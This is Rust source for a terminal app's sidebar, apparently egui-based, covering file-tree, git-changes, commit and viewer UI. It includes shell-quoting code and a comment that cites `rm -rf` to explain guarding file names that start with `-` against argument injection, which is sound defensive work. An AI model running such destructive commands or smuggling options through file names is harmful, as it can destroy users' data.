    } else if p.is_empty() || !p.chars().enumerate().all(|(i, c)| c.is_alphanumeric() || "_-./:@+,".contains(c) || (i > 0 && "=%".contains(c))) {
        // Single quotes, closed around each `'` and `\` to write them escaped outside: bash and zsh read
        // nothing inside single quotes, but fish reads `\'` and `\\` there. Everything else (`~`, `{a,b}`,
        // `!`, `[`, `#`, `=` and `%` at the start) is quoted too: each of them expands in some shell.
        let mut q = String::from("'");
        for c in p.chars() {
            match c {
                '\'' => q.push_str("'\\''"),
                '\\' => q.push_str("'\\\\'"),
                c => q.push(c),
            }
        }
        q.push('\'');
        q
    } else {
        p.to_string()
    }
}

const EXTRA_HEAD_H: f32 = 30.0;
/// Smallest height an Explorer pane can be dragged down to.
const PANE_MIN_H: f32 = 60.0;

/// What a click on an extra folder's header asks for.
#[derive(Default)]
struct FolderHead {
    toggle: bool,
    remove: bool,
    action: Option<UiAction>,
}

/// Everything one Explorer tree needs while it is drawn, and what it asks for.
struct TreeCx<'a> {
    theme: &'a Theme,
    snap: &'a Snapshot,
    /// Typed paths are relative to this folder (the focused pane's).
    base: &'a Path,
    expanded: &'a HashSet<PathBuf>,
    hide_ignored: bool,
    actions: &'a mut Vec<UiAction>,
    dragging: &'a mut Option<PathBuf>,
    toggled: Option<PathBuf>,
    preview: Option<(PathBuf, String)>,
    /// A folder to add as its own Explorer section.
    pin: Option<PathBuf>,
    /// A folder to make a Launchpad launcher for.
    launcher: Option<PathBuf>,
}

impl<'a> TreeCx<'a> {
    fn new(
        theme: &'a Theme,
        snap: &'a Snapshot,
        base: &'a Path,
        expanded: &'a HashSet<PathBuf>,
        hide_ignored: bool,
        actions: &'a mut Vec<UiAction>,
        dragging: &'a mut Option<PathBuf>,
    ) -> Self {
        Self { theme, snap, base, expanded, hide_ignored, actions, dragging, toggled: None, preview: None, pin: None, launcher: None }
    }
}

impl Sidebar {
    pub fn new(ctx: egui::Context) -> Self {
        let (tx, rx) = channel::<Req>();
        let snap: Arc<Mutex<Option<Arc<Snapshot>>>> = Arc::default();
        let loaded_view: Arc<Mutex<Option<FileView>>> = Arc::default();
        let usage = crate::usage::Usage::new(ctx.clone());
        let extra_snaps: Arc<Mutex<Vec<Arc<Snapshot>>>> = Arc::default();
        let (snap2, view2, extra2) = (snap.clone(), loaded_view.clone(), extra_snaps.clone());
        std::thread::Builder::new()
            .name("s-term-sidebar".into())
            .spawn(move || {
                let mut w = Watch::default();
                loop {
                    match rx.recv_timeout(Duration::from_millis(1200)) {
                        Ok(Req::Watch(new)) => w = new,
                        Ok(Req::Diff { root, rel, untracked }) => {
                            *lock(&view2) = Some(load_diff(&root, &rel, untracked));
                            ctx.request_repaint();
                            continue;
                        }
                        Ok(Req::Preview(p, title)) => {
                            *lock(&view2) = Some(load_preview(&p, title));
                            ctx.request_repaint();
                            continue;
                        }
                        Ok(Req::GitStage { root, rel, stage }) => {
                            let args: &[&str] = if stage { &["add", "--", &rel] } else { &["restore", "--staged", "--", &rel] };
                            // The user's own `git add`: the repository's filters run, as they would in the shell.
                            let _ = run_for(git_cmd(&root).args(args), GIT_TIMEOUT);
                            // Fall through to immediately rebuild the snapshot so the UI reflects the change.
                        }
                        Err(RecvTimeoutError::Timeout) => {}
                        Err(RecvTimeoutError::Disconnected) => return,
                    }
                    if let Some(d) = &w.dir {
                        let s = build_snapshot(d, &w.expanded, w.show_hidden);
                        *lock(&snap2) = Some(Arc::new(s));
                        ctx.request_repaint();
                    }
                    let extras: Vec<Arc<Snapshot>> = w.extras.iter().filter(|f| f.is_dir()).map(|f| Arc::new(build_folder(f, &w.expanded, w.show_hidden))).collect();
                    if !extras.is_empty() || !lock(&extra2).is_empty() {
                        *lock(&extra2) = extras;
                        ctx.request_repaint();
                    }
                }
            })
            .expect("spawn sidebar thread");

        Self {
            open: false,
            tab: Tab::Changes,
            expanded: HashSet::new(),
            extra_expanded: HashSet::new(),
            collapsed: HashSet::new(),
            pane_weights: HashMap::new(),
            sent: Watch::default(),
            extra_snaps,
            adding: None,
            adding_focus: false,
            filter: String::new(),
            typing: false,
            picked: Arc::default(),
            watching: None,
            cwd: None,
            up_stack: Vec::new(),
            watched_root: None,
            shown: None,
            last_follow: Instant::now() - Duration::from_secs(10),
            tx,
            snap,
            loaded_view,
            viewer: None,
            viewer_loading: false,
            viewer_tex: None,
            viewer_sel: None,
            viewer_jump_line: None,
            viewer_highlight_line: None,
            md_rendered: true,
            md_cache: Default::default(),
            dragging: None,
            usage,
            usage_ui: Default::default(),
            agents: Vec::new(),
            focused_pane: None,
            launchpad: Default::default(),
            history_ui: Default::default(),
        }
    }

    pub fn toggle(&mut self) {
        self.open = !self.open;
    }

    pub fn view(&self) -> Tab {
        self.tab
    }

    /// Rail click: open on `tab`, or close if it is already showing.
    pub fn toggle_view(&mut self, tab: Tab) {
        if self.open && self.tab == tab {
            self.open = false;
        } else {
            self.open = true;
            self.tab = tab;
        }
    }

    pub fn show_view(&mut self, tab: Tab) {
        self.open = true;
        self.tab = tab;
    }

    /// A text field in the panel has the keyboard, so keys must not also go to the shell.
    pub fn typing(&self) -> bool {
        self.typing || self.launchpad.typing
    }

    /// Opens the Launchpad with a new launcher for `dir` (default: the followed folder).
    pub fn new_launcher(&mut self, dir: Option<PathBuf>) {
        self.show_view(Tab::Launch);
        let dir = dir.or_else(|| self.cwd.clone());
        self.launchpad.new_draft(dir.as_deref());
    }

    /// Screenshot mode: sample agents in the AI view, in place of the real ones.
    pub fn agents_demo(&mut self, agents: Vec<crate::usage_ui::AgentPane>, data: HashMap<u32, crate::usage::PaneAgent>) {
        self.agents = agents;
        self.usage_ui.demo = Some(data);
    }

    /// What an agent's conversation has cost so far, from the usage snapshot `snap` (or screenshot mode's samples).
    pub fn agent_cost(&self, snap: Option<&crate::usage::Snapshot>, a: &crate::usage_ui::AgentPane) -> Option<String> {
        match &self.usage_ui.demo {
            Some(d) => crate::usage_ui::cost_in(d, a),
            None => crate::usage_ui::cost_in(&snap?.agents, a),
        }
    }

    /// Latest git/files snapshot of the followed folder (also used by the stage head's Changes count).
    pub fn snapshot(&self) -> Option<Arc<Snapshot>> {
        lock(&self.snap).clone().filter(|s| Some(&s.dir) == self.watching.as_ref())
    }

    pub fn follow(&mut self, cwd: Option<PathBuf>) {
        self.last_follow = Instant::now();
        self.usage.set_focus(cwd.clone());
        // A new cwd ends any browsing above it: the Explorer jumps back to the pane's folder.
        if cwd.is_some() && cwd != self.cwd {
            self.cwd = cwd.clone();
            self.up_stack.clear();
            if cwd != self.watching {
                self.watching = cwd;
                self.send_watch();
            }
        }
    }

    /// Explorer "up": show the parent of the tree's current top folder.
    fn go_up(&mut self) {
        let Some(top) = self.snapshot().map(|s| s.root.clone()).or_else(|| self.watching.clone()) else { return };
        if let Some(parent) = top.parent() {
            if let Some(w) = self.watching.replace(parent.to_path_buf()) {
                self.up_stack.push(w);
            }
            self.send_watch();
        }
    }

    /// Explorer "down": undo the last "up".
    fn go_down(&mut self) {
        if let Some(prev) = self.up_stack.pop() {
            self.watching = Some(prev);
            self.send_watch();
        }
    }

    fn send_watch(&mut self) {
        let w = Watch {
            dir: self.watching.clone(),
            expanded: self.expanded.iter().chain(&self.extra_expanded).cloned().collect(),
            ..self.sent.clone()
        };
        self.sent = w.clone();
        let _ = self.tx.send(Req::Watch(w));
    }

    /// Re-sends the request when the Explorer settings changed.
    fn sync_settings(&mut self, cfg: &crate::config::Config) {
        if self.sent.extras != cfg.explorer_folders || self.sent.show_hidden != cfg.show_hidden {
            self.sent.extras = cfg.explorer_folders.clone();
            self.sent.show_hidden = cfg.show_hidden;
            self.send_watch();
        }
    }

    /// Starts adding an Explorer folder (panel button, command palette).
    pub fn start_adding(&mut self) {
        self.show_view(Tab::Files);
        self.adding.get_or_insert_with(String::new);
        self.adding_focus = true;
    }

    fn open_diff(&mut self, root: &Path, c: &Change) {
        self.viewer_loading = true;
        let untracked = c.kind == ChangeKind::Untracked;
        let _ = self.tx.send(Req::Diff { root: root.to_path_buf(), rel: c.rel.clone(), untracked });
    }

    /// The file currently being dragged out of the panel, if any.
    pub fn dragging(&self) -> Option<&Path> {
        self.dragging.as_deref()
    }

    /// Makes a row a drag source: dragging it carries `path`; releasing emits `UiAction::Drop`.
    fn drag_source(dragging: &mut Option<PathBuf>, resp: &egui::Response, path: &Path, actions: &mut Vec<UiAction>) {
        if resp.drag_started() {
            *dragging = Some(path.to_path_buf());
        }
        if resp.drag_stopped() {
            *dragging = None;
            if let Some(pos) = resp.ctx.input(|i| i.pointer.latest_pos()) {
                actions.push(UiAction::Drop(path.to_path_buf(), pos));
            }
        }
    }

    /// Floating chip that follows the pointer while a file is dragged.
    fn drag_chip(&self, ctx: &egui::Context, theme: &Theme) {
        let (Some(path), Some(pos)) = (&self.dragging, ctx.pointer_latest_pos()) else { return };
        ctx.set_cursor_icon(egui::CursorIcon::Grabbing);
        let name = path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
        let p = ctx.layer_painter(egui::LayerId::new(egui::Order::Tooltip, Id::new("s-term-drag-chip")));
        let g = p.layout_no_wrap(name, FontId::monospace(12.0), theme.text);
        let r = Rect::from_min_size(pos + vec2(14.0, 10.0), g.size() + vec2(34.0, 10.0));
        p.rect_filled(r, 7.0, theme.elevated);
        p.rect_stroke(r, 7.0, egui::Stroke::new(1.0_f32, theme.accent.gamma_multiply(0.8)));
        let (icon, ic) = file_icon(path, path.is_dir(), false, theme);
        crate::icons::draw(&p, icon, crate::icons::center_rect(pos2(r.min.x + 13.0, r.center().y), 14.0), ic);
        p.galley(pos2(r.min.x + 26.0, r.center().y - g.size().y / 2.0), g, theme.text);
    }

    /// Opens the file viewer on `path` (used by the dev screenshot tool).
    pub fn open_preview(&mut self, path: PathBuf) {
        self.open_preview_at(path, None);
    }

    /// Opens the file viewer on `path`, optionally scrolling to and highlighting a 1-based `line`.
    pub fn open_preview_at(&mut self, path: PathBuf, line: Option<usize>) {
        self.viewer_loading = true;
        self.viewer_jump_line = line;
        self.viewer_highlight_line = line;
        if line.is_some() {
            // Show raw source with line numbers when jumping to a specific line in Markdown.
            self.md_rendered = false;
        }
        let title = match line {
            Some(l) => format!("{}:{l}", path.file_name().map(|n| n.to_string_lossy()).unwrap_or_default()),
            None => path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default(),
        };
        let _ = self.tx.send(Req::Preview(path, title));
    }

    fn set_view(&mut self, v: FileView) {
        self.viewer_tex = None;
        self.viewer_sel = None;
        self.md_cache = Default::default();
        self.viewer = Some(v);
        self.viewer_loading = false;
    }

    pub fn close_viewer(&mut self) {
        self.viewer_tex = None;
        self.viewer_sel = None;
        self.viewer_jump_line = None;
        self.viewer_highlight_line = None;
        self.viewer = None;
        self.viewer_loading = false;
    }

    pub fn viewer_active(&self) -> bool {
        self.viewer.is_some() || self.viewer_loading
    }

    /// Path to type into the terminal: relative to the followed folder when possible.
    fn insert_text(base: &Path, abs: &Path) -> String {
        let p = abs.strip_prefix(base).map(|p| p.to_path_buf()).unwrap_or_else(|_| abs.to_path_buf());
        let p = p.to_string_lossy();
        // A name starting with `-` would be read as an option (`rm -rf`): `./-rf` is the same file.
        let p = if p.starts_with('-') { format!("./{p}") } else { p.into_owned() };
        format!("{} ", quote(&p))
    }

    fn path_menu(ui: &mut egui::Ui, base: &Path, abs: &Path, actions: &mut Vec<UiAction>) {
        if ui.button("Insert path into terminal").clicked() {
            actions.push(UiAction::Insert(Self::insert_text(base, abs)));
            ui.close_menu();
        }
        if ui.button("Copy path").clicked() {
            actions.push(UiAction::Copy(abs.to_string_lossy().into_owned()));
            ui.close_menu();
        }
        if ui.button("Open with default app").clicked() {
            actions.push(UiAction::OpenExternal(abs.to_path_buf()));
            ui.close_menu();
        }
    }

    // ------------------------------------------------------------------------------- panel UI

    /// Every frame, before the panel's contents and whether or not a layout shows them: a file the worker loaded for the
    /// viewer, the chip of a file being dragged, the settings the panel follows, and a new project's tree starting
    /// collapsed. `typing` is set again by whichever of the panel's fields has the keyboard.
    pub fn begin(&mut self, ctx: &egui::Context, theme: &Theme, cfg: &crate::config::Config) {
        self.typing = false;
        self.launchpad.typing = false;
        self.take_loaded();
        self.drag_chip(ctx, theme);
        self.sync_settings(cfg);
        self.shown = self.snapshot();
        if let Some(s) = &self.shown {
            if self.watched_root.as_ref() != Some(&s.root) {
                // New project: start with a collapsed tree.
                self.watched_root = Some(s.root.clone());
                self.expanded.clear();
            }
        }
    }

    /// The panel's contents in `ui`: the view's heading and its buttons, then the view (`Tab`). `runs` is what each
    /// Launchpad launcher's pane is doing; `hist` is the History. Clicks that the app carries out go to `actions`.
    pub fn panel_ui(&mut self, ui: &mut egui::Ui, theme: &Theme, cfg: &mut crate::config::Config, runs: &crate::launchpad::Statuses, hist: &crate::history::History, actions: &mut Vec<UiAction>) {
        let snap = self.shown.clone();
        let (title, count) = match self.tab {
            Tab::Changes => ("SOURCE CONTROL", snap.as_ref().and_then(|s| s.git.as_ref()).map(|g| g.changes.len())),
            Tab::Files => ("EXPLORER", None),
            Tab::Launch => ("LAUNCHPAD", Some(runs.values().filter(|s| s.busy()).count())),
            Tab::History => ("HISTORY", None),
            Tab::Ai => ("AI USAGE", None),
        };
        ui.horizontal(|ui| {
            ui.label(RichText::new(title).size(11.0).strong().color(theme.muted));
            if let Some(n) = count.filter(|&n| n > 0) {
                ui.label(RichText::new(format!(" {n} ")).size(10.5).color(theme.bar).background_color(theme.accent));
            }
            ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                if crate::icons::button(ui, crate::icons::Icon::Close, 22.0, theme.muted, theme.header, false, Id::new("s-term-sb-close"))
                    .on_hover_text("Hide panel (Ctrl+Shift+B)")
                    .clicked()
                {
                    self.open = false;
                }
                if self.tab == Tab::Files {
                    let top = snap.as_ref().map(|s| s.root.clone());
                    let can_up = top.as_ref().is_some_and(|t| t.parent().is_some());
                    let tip = match top.as_ref().and_then(|t| t.parent()) {
                        Some(p) => format!("Up to {}  ·  cd in the terminal to come back", p.display()),
                        None => "Already at the top".into(),
                    };
                    let color = if can_up { theme.muted } else { theme.muted.gamma_multiply(0.4) };
                    if crate::icons::button(ui, crate::icons::Icon::ArrowUp, 22.0, color, theme.header, false, Id::new("s-term-sb-up"))
                        .on_hover_text(tip)
                        .clicked()
                        && can_up
                    {
                        self.go_up();
                    }
                    let can_down = !self.up_stack.is_empty();
                    let tip = match self.up_stack.last() {
                        Some(p) => format!("Back to {}", p.display()),
                        None => "Already at the terminal's folder".into(),
                    };
                    let color = if can_down { theme.muted } else { theme.muted.gamma_multiply(0.4) };
                    if crate::icons::button(ui, crate::icons::Icon::ArrowDown, 22.0, color, theme.header, false, Id::new("s-term-sb-down"))
                        .on_hover_text(tip)
                        .clicked()
                    {
                        self.go_down();
                    }
                }
                if self.tab == Tab::History
                    && !hist.entries.is_empty()
                    && crate::icons::button(ui, crate::icons::Icon::Trash, 22.0, theme.muted, theme.header, self.history_ui.confirm_clear, Id::new("s-term-sb-hist-clear"))
                        .on_hover_text("Clear history")
                        .clicked()
                {
                    self.history_ui.confirm_clear = !self.history_ui.confirm_clear;
                }
                if self.tab == Tab::Launch
                    && crate::icons::button(ui, crate::icons::Icon::Plus, 22.0, theme.muted, theme.header, self.launchpad.editing_new(), Id::new("s-term-sb-launch-add"))
                        .on_hover_text("New launcher")
                        .clicked()
                {
                    if self.launchpad.editing_new() {
                        self.launchpad.close_editor();
                    } else {
                        self.launchpad.new_draft(self.cwd.as_deref());
                    }
                }
                if self.tab == Tab::Files
                    && crate::icons::button(ui, crate::icons::Icon::Plus, 22.0, theme.muted, theme.header, self.adding.is_some(), Id::new("s-term-sb-add"))
                        .on_hover_text("Add a folder to the Explorer")
                        .clicked()
                {
                    self.adding = if self.adding.is_some() { None } else { Some(String::new()) };
                    self.adding_focus = self.adding.is_some();
                }
            });
        });
        ui.add_space(8.0);

        if self.tab == Tab::Ai {
            let usage = self.usage.snapshot();
            egui::ScrollArea::vertical().auto_shrink(false).show(ui, |ui| {
                match crate::usage_ui::tab(ui, theme, usage.as_deref(), &mut self.usage_ui, cfg, &self.agents, self.focused_pane) {
                    Some(crate::usage_ui::Pick::Go(a)) => actions.push(UiAction::FocusPane(a.window, a.pane)),
                    Some(crate::usage_ui::Pick::Answer(a, k)) => actions.extend(a.menu.clone().map(|m| UiAction::Answer(a.pane, m, k))),
                    None => {}
                }
            });
            return;
        }
        if self.tab == Tab::Files {
            self.files(ui, theme, snap.as_deref(), cfg, actions);
            return;
        }
        if self.tab == Tab::Launch {
            let cwd = self.cwd.clone();
            egui::ScrollArea::vertical().auto_shrink(false).show(ui, |ui| {
                crate::launchpad::panel(ui, theme, &mut self.launchpad, cfg, runs, cwd.as_deref(), actions);
            });
            return;
        }
        if self.tab == Tab::History {
            egui::ScrollArea::vertical().auto_shrink(false).show(ui, |ui| {
                crate::history::panel(ui, theme, &mut self.history_ui, hist, actions);
            });
            return;
        }
        let Some(snap) = snap else {
            ui.add_space(20.0);
            ui.vertical_centered(|ui| ui.label(RichText::new("Loading…").color(theme.muted)));
            return;
        };
        self.header(ui, theme, &snap);
        ui.add_space(10.0);
        egui::ScrollArea::vertical().auto_shrink(false).show(ui, |ui| self.changes(ui, theme, &snap, actions));
    }

    /// Every frame, after the panel's contents: clears a drag whose row vanished (panel closed, folder collapsed), now
    /// that the rows had their chance to report the drop, so the chip doesn't stick to the pointer.
    pub fn end(&mut self, ctx: &egui::Context) {
        if self.dragging.is_some() && !ctx.input(|i| i.pointer.any_down()) {
            self.dragging = None;
        }
    }

    /// Project card: folder icon, name, branch chip, path.
    fn header(&self, ui: &mut egui::Ui, theme: &Theme, snap: &Snapshot) {
        let name = snap.root.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_else(|| "/".into());
        let home = std::env::var("HOME").unwrap_or_default();
        let mut shown = snap.dir.to_string_lossy().into_owned();
        if !home.is_empty() && shown.starts_with(&home) {
            shown = format!("~{}", &shown[home.len()..]);
        }
        crate::usage_ui::card(ui, theme, |ui| {
            ui.horizontal(|ui| {
                let (r, _) = ui.allocate_exact_size(vec2(30.0, 30.0), Sense::hover());
                ui.painter().rect_filled(r, 8.0, theme.header_focused);
                crate::icons::draw(ui.painter(), crate::icons::Icon::Folder, crate::icons::center_rect(r.center(), 16.0), theme.accent);
                ui.vertical(|ui| {
                    ui.label(RichText::new(name).size(14.0).strong().color(theme.text));
                    ui.label(RichText::new(shown).monospace().size(10.5).color(theme.muted));
                });
            });
            if let Some(g) = &snap.git {
                ui.add_space(6.0);
                // Right side (change count, ahead/behind) is placed first; the branch gets the space that's
                // left and ends in "…" when it doesn't fit, so a long branch name never runs into it.
                let (r, resp) = ui.allocate_exact_size(vec2(ui.available_width(), 18.0), Sense::hover());
                let p = ui.painter();
                let cy = r.center().y;
                let n = g.changes.len();
                let (txt, col) = if n == 0 { ("clean".to_string(), c32(theme.palette[2])) } else { (format!("{n} changed"), c32(theme.palette[3])) };
                let rg = p.layout_no_wrap(txt, FontId::proportional(11.0), col);
                let mut x = r.max.x - rg.size().x;
                p.galley(pos2(x, cy - rg.size().y / 2.0), rg, col);
                let mut ab = Vec::new();
                if g.ahead > 0 {
                    ab.push(format!("↑{}", g.ahead));
                }
                if g.behind > 0 {
                    ab.push(format!("↓{}", g.behind));
                }
                if !ab.is_empty() {
                    let ag = p.layout_no_wrap(ab.join(" "), FontId::monospace(11.5), theme.muted);
                    x -= ag.size().x + 8.0;
                    p.galley(pos2(x, cy - ag.size().y / 2.0), ag, theme.muted);
                }
                crate::icons::draw(p, crate::icons::Icon::Git, crate::icons::center_rect(pos2(r.min.x + 7.0, cy), 14.0), theme.accent2);
                let mut job = egui::text::LayoutJob::simple_singleline(g.branch.clone(), FontId::monospace(12.0), theme.accent2);
                job.wrap = egui::text::TextWrapping { max_width: (x - 12.0 - (r.min.x + 20.0)).max(10.0), max_rows: 1, break_anywhere: true, overflow_character: Some('…') };
                let bg = p.layout_job(job);
                p.galley(pos2(r.min.x + 20.0, cy - bg.size().y / 2.0), bg, theme.accent2);
                resp.on_hover_text(&g.branch);
            }
        });
    }

    fn section(ui: &mut egui::Ui, theme: &Theme, text: &str) {
        ui.add_space(8.0);
        ui.label(RichText::new(text).monospace().size(10.5).color(theme.muted));
        ui.add_space(2.0);
    }

    /// One list row; returns its response. `paint` draws the content inside the row rect.
    fn row(ui: &mut egui::Ui, theme: &Theme, id: Id, paint: impl FnOnce(&egui::Painter, Rect)) -> egui::Response {
        // Stable id (not a positional one) so a drag survives the tree refreshing under it.
        let (_, rect) = ui.allocate_space(vec2(ui.available_width(), ROW_H));
        let resp = ui.interact(rect, id.with("row"), Sense::click_and_drag());
        let hover = ui.ctx().animate_bool_with_time(id, resp.hovered(), 0.1);
        if hover > 0.0 {
            ui.painter().rect_filled(rect, 5.0, lerp_color(Color32::TRANSPARENT, theme.header, hover));
        }
        paint(&ui.painter().with_clip_rect(rect), rect);
        resp
    }

    fn changes(&mut self, ui: &mut egui::Ui, theme: &Theme, snap: &Snapshot, actions: &mut Vec<UiAction>) {
        let Some(g) = &snap.git else {
            ui.add_space(12.0);
            ui.label(RichText::new("Not a git repository.\nThe Files tab still works.").color(theme.muted));
            return;
        };
        if g.changes.is_empty() {
            ui.add_space(12.0);
            ui.vertical_centered(|ui| ui.label(RichText::new("✓ Working tree clean").color(c32(theme.palette[2]))));
        }
        // Names in the interface's face; the badges, counts and ages stay monospace, as figures.
        let font = FontId::proportional(13.0);
        let small = FontId::monospace(11.0);
        let mut open = None;
        let mut stage_req: Option<(String, bool)> = None;
        for c in &g.changes {
            let (when, age) = ago(c.mtime);
            let recent = (1.0 - age / RECENT_SECS).clamp(0.0, 1.0);
            let (dir, name) = match c.rel.rsplit_once('/') {
                Some((d, n)) => (format!("{d}/"), n.to_string()),
                None => (String::new(), c.rel.clone()),
            };
            let resp = Self::row(ui, theme, Id::new(("s-term-ch", &c.rel)), |p, r| {
                let kc = c.kind.color(theme);
                let badge = Rect::from_min_size(pos2(r.min.x + 6.0, r.center().y - 8.0), vec2(16.0, 16.0));
                p.rect_filled(badge, 4.0, kc.gamma_multiply(0.18));
                p.text(badge.center(), Align2::CENTER_CENTER, c.kind.badge(), small.clone(), kc);
                if c.staged {
                    p.circle_filled(pos2(badge.max.x, badge.min.y + 1.0), 2.5, c32(theme.palette[2]));
                }

                // Right side: +adds −dels and age.
                let mut x = r.max.x - 6.0;
                let rr = p.text(pos2(x, r.center().y), Align2::RIGHT_CENTER, &when, small.clone(), lerp_color(theme.muted, theme.accent, recent));
                x = rr.min.x - 8.0;
                if let Some(d) = c.dels.filter(|&d| d > 0) {
                    let rr = p.text(pos2(x, r.center().y), Align2::RIGHT_CENTER, format!("−{d}"), small.clone(), c32(theme.palette[1]));
                    x = rr.min.x - 4.0;
                }
                if let Some(a) = c.adds.filter(|&a| a > 0) {
                    let rr = p.text(pos2(x, r.center().y), Align2::RIGHT_CENTER, format!("+{a}"), small.clone(), c32(theme.palette[2]));
                    x = rr.min.x - 4.0;
                }

                let text_clip = p.with_clip_rect(Rect::from_min_max(r.min, pos2(x - 4.0, r.max.y)));
                // The name keeps what room there is, cut with "…"; its folder takes what is left, losing its start.
                let room = x - 4.0 - (badge.max.x + 8.0);
                let name = s_style::chrome::elide_title(&p, &name, &font, room);
                let nr = text_clip.text(pos2(badge.max.x + 8.0, r.center().y), Align2::LEFT_CENTER, name, font.clone(), theme.text);
                if !dir.is_empty() && x - 4.0 - (nr.max.x + 6.0) > 24.0 {
                    let dir = s_style::chrome::elide_title(&p, &format!("/{dir}"), &small, x - 4.0 - (nr.max.x + 6.0));
                    text_clip.text(pos2(nr.max.x + 6.0, r.center().y), Align2::LEFT_CENTER, dir.strip_prefix('/').unwrap_or(&dir), small.clone(), theme.muted);
                }
                if recent > 0.0 {
                    p.circle_filled(pos2(r.min.x + 2.0, r.center().y), 2.5, theme.accent.gamma_multiply(recent));
                }
            });
            let tip = if c.staged && c.unstaged {
                format!("{}  ·  staged + unstaged  ·  right-click to stage/unstage", c.rel)
            } else if c.staged {
                format!("{}  ·  staged  ·  right-click to unstage", c.rel)
            } else {
                format!("{}  ·  right-click to stage", c.rel)
            };
            let resp = resp.on_hover_text(tip);
            if resp.clicked() {
                open = Some(c);
            }
            if resp.middle_clicked() {
                actions.push(UiAction::Insert(Self::insert_text(&snap.dir, &snap.root.join(&c.rel))));
            }
            Self::drag_source(&mut self.dragging, &resp, &snap.root.join(&c.rel), actions);
            resp.context_menu(|ui| {
                if c.unstaged && ui.button("Stage file  (git add)").clicked() {
                    stage_req = Some((c.rel.clone(), true));
                    ui.close_menu();
                }
                if c.staged && ui.button("Unstage file").clicked() {
                    stage_req = Some((c.rel.clone(), false));
                    ui.close_menu();
                }
                ui.separator();
                Self::path_menu(ui, &snap.dir, &snap.root.join(&c.rel), actions);
            });
        }
        if let Some((rel, stage)) = stage_req {
            let _ = self.tx.send(Req::GitStage { root: snap.root.clone(), rel, stage });
        }
        if let Some(c) = open {
            self.viewer_jump_line = None;
            self.viewer_highlight_line = None;
            self.open_diff(&snap.root, c);
        }
        if g.truncated {
            ui.label(RichText::new(format!("… showing first {MAX_CHANGES}")).color(theme.muted));
        }

        if !g.commits.is_empty() {
            Self::section(ui, theme, "RECENT COMMITS");
            for c in &g.commits {
                Self::commit_row(ui, theme, c, actions);
            }
        }
    }

    /// Two-line commit row: avatar, subject, then author · hash · age, with an AI badge.
    fn commit_row(ui: &mut egui::Ui, theme: &Theme, c: &Commit, actions: &mut Vec<UiAction>) {
        let (r, resp) = ui.allocate_exact_size(vec2(ui.available_width(), 38.0), CLICK);
        let hover = ui.ctx().animate_bool_with_time(Id::new(("s-term-commit", &c.hash)), resp.hovered(), 0.1);
        if hover > 0.0 {
            ui.painter().rect_filled(r, 5.0, lerp_color(Color32::TRANSPARENT, theme.header, hover));
        }
        let p = ui.painter().with_clip_rect(r);
        let small = FontId::monospace(11.0);
        let col = author_color(&c.author);

        let ac = pos2(r.min.x + 16.0, r.center().y);
        p.circle_filled(ac, 11.0, col.gamma_multiply(0.25));
        p.circle_stroke(ac, 11.0, egui::Stroke::new(1.0_f32, col.gamma_multiply(0.7)));
        p.text(ac, Align2::CENTER_CENTER, initials(&c.author), FontId::proportional(10.5), col);
        if let Some(agent) = c.agent() {
            // Badge on the avatar's corner (Clawd is wider than tall).
            match agent {
                Agent::Claude => {
                    let bc = ac + vec2(10.0, 8.0);
                    p.rect_filled(Rect::from_center_size(bc, vec2(20.0, 14.0)), 4.0, theme.bar);
                    crate::usage_ui::claude_icon(&p, bc, 4.0);
                }
                Agent::Gemini => {
                    let bc = ac + vec2(8.5, 8.0);
                    p.circle_filled(bc, 6.0, theme.bar);
                    crate::usage_ui::gemini_icon(&p, bc, 5.0);
                }
            }
        }

        let x = r.min.x + 34.0;
        let top = r.min.y + 11.0;
        let bottom = r.min.y + 27.0;
        let wr = p.text(pos2(r.max.x - 6.0, top), Align2::RIGHT_CENTER, short_age(&c.when), small.clone(), theme.muted);
        // The subject is prose: the interface's face, cut with "…" before the age.
        let font = FontId::proportional(13.0);
        let subject = s_style::chrome::elide_title(&p, &c.subject, &font, wr.min.x - 8.0 - x);
        p.with_clip_rect(Rect::from_min_max(r.min, pos2(wr.min.x - 6.0, r.max.y))).text(pos2(x, top), Align2::LEFT_CENTER, subject, font, theme.text);
        let ar = p.text(pos2(x, bottom), Align2::LEFT_CENTER, &c.author, FontId::proportional(11.5), col);
        let mut tail = format!("  {}", c.hash);
        if !c.coauthors.is_empty() {
            let names: Vec<&str> = c.coauthors.iter().map(|a| a.split(" <").next().unwrap_or(a)).collect();
            tail = format!(" + {}{tail}", names.join(", "));
        }
        p.text(pos2(ar.max.x, bottom), Align2::LEFT_CENTER, tail, small, theme.muted);

        let resp = resp.on_hover_ui(|ui| {
            ui.label(RichText::new(&c.subject).strong());
            ui.label(RichText::new(format!("{} <{}>", c.author, c.email)).color(col));
            for a in &c.coauthors {
                ui.label(RichText::new(format!("Co-authored-by: {a}")).color(theme.muted));
            }
            ui.label(RichText::new(format!("{} · {} ({})", c.hash, c.date, c.when)).monospace().color(theme.muted));
            ui.label(RichText::new("Middle-click: insert hash · right-click: copy").size(10.5).color(theme.muted));
        });
        if resp.middle_clicked() {
            actions.push(UiAction::Insert(format!("{} ", c.hash)));
        }
        resp.context_menu(|ui| {
            if ui.button("Insert hash into terminal").clicked() {
                actions.push(UiAction::Insert(format!("{} ", c.hash)));
                ui.close_menu();
            }
            if ui.button("Copy hash").clicked() {
                actions.push(UiAction::Copy(c.hash.clone()));
                ui.close_menu();
            }
            if ui.button("Copy author").clicked() {
                actions.push(UiAction::Copy(format!("{} <{}>", c.author, c.email)));
                ui.close_menu();
            }
        });
    }

    fn tree(ui: &mut egui::Ui, cx: &mut TreeCx<'_>, dir: &Path, depth: usize) {
        let (theme, snap) = (cx.theme, cx.snap);
        let Some(entries) = snap.tree.get(dir) else {
            if depth > 0 {
                ui.label(RichText::new("    …").color(theme.muted));
            }
            return;
        };
        // Names in the interface's face and ink, as Roster sets every row; the icon and git's colours say what each is.
        let font = FontId::proportional(13.0);
        let small = FontId::proportional(11.5);
        let mut shown = 0;
        for e in entries {
            let is_open = e.is_dir && cx.expanded.contains(&e.path);
            let git = snap.git.as_ref();
            let ignored = git.is_some_and(|g| g.ignored.contains(&e.path));
            if ignored && cx.hide_ignored {
                continue;
            }
            shown += 1;
            let kind = git.and_then(|g| g.by_path.get(&e.path).copied());
            // A folder is "dirty" if anything inside it changed.
            let dirty_dir = e.is_dir && git.is_some_and(|g| g.by_path.keys().any(|p| p.starts_with(&e.path)));
            let (when, age) = ago(e.mtime);
